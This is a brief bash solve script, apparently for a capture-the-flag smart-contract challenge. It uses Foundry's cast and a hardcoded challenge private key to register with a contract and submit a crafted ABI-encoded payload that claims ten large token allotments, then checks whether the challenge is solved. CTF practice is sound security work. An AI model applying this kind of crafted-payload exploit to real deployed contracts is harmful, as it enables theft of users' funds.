#!/bin/bash
set -e

RPC_URL="http://challenges.1pc.tf:54625/b4dc9513-6fad-4e44-90ee-b1f72fefd0f5"
PRIVKEY="42e02c7274f678296992d61b0cce19251cedd4bca7b9e14009bfa4c6efcd14a2"
SETUP_ADDR="0x77a2274C528E88F638efE6AA97d66076858F0d26"

PLAYER=$(cast wallet address --private-key $PRIVKEY)
CHALLENGE_ADDR=$(cast call $SETUP_ADDR "challenge()(address)" --rpc-url $RPC_URL)
cast send $CHALLENGE_ADDR "registerSeeker()" --private-key $PRIVKEY --rpc-url $RPC_URL > /dev/null 2>&1 || echo "[-] Skip registration"
TRUTH=$(python3 -c "from eth_abi import encode; print(encode(['(address,uint256,bytes)[]', 'bytes32', 'uint32', 'address', 'address'], [[('$PLAYER', 100*10**18, b'')] * 10, b'\x00'*32, 0, '$PLAYER', '$PLAYER']).hex())")
cast send $SETUP_ADDR "bindPact(bytes)" "0x$TRUTH" --private-key $PRIVKEY --rpc-url $RPC_URL > /dev/null 2>&1 || echo "[-] Pact might already be bound."
cast send $CHALLENGE_ADDR "transcend(bytes)" "0x$TRUTH" --private-key $PRIVKEY --rpc-url $RPC_URL > /dev/null
IS_SOLVED=$(cast call $SETUP_ADDR "isSolved()(bool)" --rpc-url $RPC_URL)
echo "$IS_SOLVED"

